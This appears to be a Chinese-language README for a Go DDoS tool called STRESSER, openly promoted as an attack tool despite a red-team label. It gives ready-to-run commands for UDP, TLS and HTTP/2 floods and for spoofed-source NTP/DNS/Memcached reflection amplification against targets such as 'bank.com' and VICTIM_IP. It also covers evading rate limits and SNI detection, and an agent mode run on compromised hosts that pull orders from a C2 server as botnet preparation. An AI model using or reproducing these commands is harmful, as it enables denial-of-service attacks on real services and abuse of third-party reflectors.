# ⚡ STRESSER - 超级网络压力测试框架

> **“使用STRESSER，开启你的第一次DDoS攻击吧”**

<p align="center">
  <img src="https://img.shields.io/badge/Platform-Linux%20%7C%20Windows%20%7C%20OSX-blueviolet?style=for-the-badge"/>
  <img src="https://img.shields.io/badge/Protocols-7%2B-red?style=for-the-badge"/>
  <img src="https://img.shields.io/badge/Layer-L3%20to%20L7-black?style=for-the-badge"/>
  <img src="https://img.shields.io/badge/License-MIT-critical?style=for-the-badge"/>
</p>

```
   ▄▄▄▄▄▄▄▄▄▄▄  ▄▄▄▄▄▄▄▄▄▄▄  ▄▄▄▄▄▄▄▄▄▄▄  ▄▄▄▄▄▄▄▄▄▄▄  ▄▄▄▄▄▄▄▄▄▄▄ 
  ▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌
  ▐░█▀▀▀▀▀▀▀█░▌▐░█▀▀▀▀▀▀▀█░▌▐░█▀▀▀▀▀▀▀█░▌▐░█▀▀▀▀▀▀▀█░▌▐░█▀▀▀▀▀▀▀▀▀ 
  ▐░▌       ▐░▌▐░▌       ▐░▌▐░▌       ▐░▌▐░▌       ▐░▌▐░▌          
  ▐░█▄▄▄▄▄▄▄█░▌▐░█▄▄▄▄▄▄▄█░▌▐░▌       ▐░▌▐░▌       ▐░▌▐░█▄▄▄▄▄▄▄▄▄ 
  ▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌▐░▌       ▐░▌▐░▌       ▐░▌▐░░░░░░░░░░░▌
  ▐░█▀▀▀▀▀▀▀█░▌▐░█▀▀▀▀▀▀▀█░▌▐░▌       ▐░▌▐░▌       ▐░▌ ▀▀▀▀▀▀▀▀▀█░▌
  ▐░▌       ▐░▌▐░▌       ▐░▌▐░▌       ▐░▌▐░▌       ▐░▌          ▐░▌
  ▐░█▄▄▄▄▄▄▄█░▌▐░▌       ▐░▌▐░█▄▄▄▄▄▄▄█░▌▐░█▄▄▄▄▄▄▄█░▌ ▄▄▄▄▄▄▄▄▄█░▌
  ▐░░░░░░░░░░░▌▐░▌       ▐░▌▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌
   ▀▀▀▀▀▀▀▀▀▀▀  ▀         ▀  ▀▀▀▀▀▀▀▀▀▀▀  ▀▀▀▀▀▀▀▀▀▀▀  ▀▀▀▀▀▀▀▀▀▀▀ 
```

**一个为红队、渗透测试者和网络压力研究人员打造的瑞士军刀。**  
支持 **7 种攻击向量**，内置 **反射放大库**，**TLS 指纹混淆**，**代理轮换**，**分布式 Agent** 和 **QUIC 协议**。  
突破传统压测工具的边界，直击现代防御体系的弱点。

---

## 🔥 核心能力

| 模块 | 说明 | 隐蔽性 | 破坏力 |
|------|------|--------|--------|
| **TCP Flood** | 全连接/半开，代理池，连接复用 | ⭐⭐⭐ | ⭐⭐⭐ |
| **UDP Flood** | 无连接洪水，随机端口，io_uring 预备 | ⭐⭐ | ⭐⭐⭐⭐ |
| **HTTP Flood** | HTTP/1.1 & HTTP/2，随机 UA，TLS 指纹随机 | ⭐⭐⭐⭐⭐ | ⭐⭐⭐ |
| **Reflection Amplification** | NTP/DNS/Memcached/SSDP/SNMP/Portmap 伪造源 IP | ⭐⭐⭐⭐ | ⭐⭐⭐⭐⭐ |
| **Loop Attack** | TCP SYN 反射，绕过来源检查 | ⭐⭐⭐⭐⭐ | ⭐⭐⭐⭐ |
| **TLS Flood** | 快速握手，ClientHello 洪水，指纹轮换 | ⭐⭐⭐ | ⭐⭐⭐⭐ |
| **QUIC Flood** | UDP + TLS 1.3，多流并发 | ⭐⭐⭐⭐ | ⭐⭐⭐⭐ |

> 所有模式均支持 **速率限制**、**多进程**、**代理池** 和 **自动降级**。

---

## 💀 攻击链路展示

```
┌─────────────┐       SOCKS5/HTTP/SSH       ┌─────────────┐
│   Agent-1   │ ─────────────────────────► │             │
│  (Windows)  │                             │   TARGET    │
├─────────────┤     反射放大 (伪造源IP)      │  (受害IP)   │
│   Agent-2   │ ─────────────────────────► │             │
│   (Linux)   │                             └─────────────┘
├─────────────┤       TLS 指纹随机化               ▲
│   Agent-N   │ ─────────────────────────►        │
│   (AWS)     │                             ┌─────────────┐
└─────────────┘                             │ Reflectors  │
     ▲                                       │  (NTP/DNS)  │
     │ Task Pull / Result Push              └─────────────┘
┌─────────────┐
│   Master    │
│  (Control)  │
└─────────────┘
```

---

## 🛠️ 安装

```bash
# 克隆黑暗圣器
git clone https://github.com/stresser-project/stresser.git
cd stresser

# 编译 - 释放恶魔
go build -ldflags="-s -w" -o stresser main.go

# 可选：放置到系统路径
sudo cp stresser /usr/local/bin/
```

**依赖**（自动拉取）：
- `golang.org/x/net/http2`
- `golang.org/x/net/proxy`
- `golang.org/x/time/rate`
- `github.com/quic-go/quic-go`

---

## 🧨 使用示例 (Root Only for Raw Socket)

### 1. 基础 UDP 洪水 – 打满带宽
```bash
sudo ./stresser -t 203.0.113.55 -p 80 -m udp -s 1400 -c 1000 -d 60 -k
```

### 2. 混合反射放大 – 让你的目标被自己的流量吞噬
```bash
# 准备反射器列表 (每行 IP:port 或 IP)
cat > reflectors.txt << EOF
1.2.3.4:123
5.6.7.8
9.10.11.12:11211
EOF

sudo ./stresser -t VICTIM_IP -m reflect -b ntp -l reflectors.txt -c 5000 --total 50000000000
```

### 3. TLS 洪水 – 绕过 SNI 检测
```bash
./stresser -t bank.com -p 443 -m tlsflood -q cdn.cloudflare.com -z -c 2000 -r 50000
```

### 4. HTTP/2 压测 – 模拟真实浏览器
```bash
./stresser -t api.example.com -p 443 -m http -e -2 -x POST -path /search -c 500 -d 120 --report result.html --report-format html
```

### 5. Agent 模式 – 僵尸网络预备
```bash
# 在肉鸡上执行
./stresser -g -j http://c2-server:8080
```

---

## 🧬 高级技巧

### 绕过源端口速率限制
```bash
-k  随机源端口，逃逸基于源端口的流量整形
```

### 伪造 TLS 指纹 – 模拟 Android/iOS/Chrome
`-z` 默认开启随机化，会随机选择密码套件、曲线、TLS 版本，每次握手看起来都来自不同的客户端。

### 自适应速率 – 像黑客一样思考
```bash
-a  当失败率 >30% 自动降速，<10% 且未达上限则提速。适合绕过动态限速系统。
```

### 多进程 + CPU 亲和 – 榨干每一核心
```bash
sudo ./stresser -t target -m udp -n 8 -o   # Linux only
```

---

## 🧰 命令行参考 (完整版)

| 参数 | 作用 | 隐藏技能 |
|------|------|----------|
| `-t` | 目标 | 支持域名自动解析 |
| `-p` | 端口 | 可忽略（反射模式用反射器端口） |
| `-m` | 模式 | `reflect` 自动切换协议 |
| `-c` | 并发数 | 建议 ≤ 10000（受限于系统 fd） |
| `-d` | 持续时间 | 0 表示无限（需 Ctrl+C） |
| `-s` | 包大小 | UDP 最大 65507，HTTP 为 body 长度 |
| `-r` | 速率限制 | 0 = 无限制，内核会尽力 |
| `-f` | 代理文件 | 支持 HTTP/SOCKS5 混用 |
| `-k` | 随机源端口 | 仅 TCP/UDP 原始模式有效 |
| `-a` | 自适应速率 | 根据失败率动态调整，智能躲避 |
| `-x` | HTTP 方法 | 支持任意方法（如 DELETE） |
| `-e` | TLS | 自动协商 ALPN |
| `-2` | HTTP/2 | 需要 `-e` 配合 |
| `-b` | 反射类型 | `ntp` 放大倍数最大 (~556x) |
| `-l` | 反射器列表 | 支持 IP:port 或纯 IP |
| `-q` | SNI | 可伪造为任意域名 |
| `-z` | TLS 随机化 | 默认开启，`-z=false` 关闭 |
| `-n` | 进程数 | 绕过单进程性能瓶颈 |
| `-o` | CPU 绑定 | 将进程绑定到特定核心（Linux） |
| `-g` | Agent 模式 | 无头运行，等待 Master 指令 |
| `--quic` | QUIC 模式 | 使用 UDP + TLS 1.3 |
| `--total` | 总流量限制 | 达到后自动停止 |
| `-w` | 向导模式 | 交互式生成命令 |
| `--report` | 保存报告 | 支持 text/json/html |

---

## 📜 报告样例

```json
{
  "target": "203.0.113.55:80",
  "mode": "reflect",
  "duration": 30.2,
  "sentPackets": 1523442,
  "sentBytes": 101234567,
  "avgPPS": 50445,
  "successRate": 99.87,
  "systemInfo": {
    "os": "linux",
    "cpuCount": 8,
    "memoryMB": 512
  }
}
```

HTML 报告自带图表样式，可直接用于提交渗透测试报告。

---

> **“能力越大，我越大。”**  
---

## 🧙 致敬

本工具吸收了许多开源项目的灵感：  
- [quic-go](https://github.com/quic-go/quic-go) – QUIC 实现  
- [golang.org/x/net](https://pkg.go.dev/golang.org/x/net) – HTTP/2 和代理  
- 社区反射放大器列表项目  

**保持好奇心，但别越界。**

---

<p align="center">
  <i>“There is no patch for human stupidity.”</i> – <b>Unknown</b>
</p>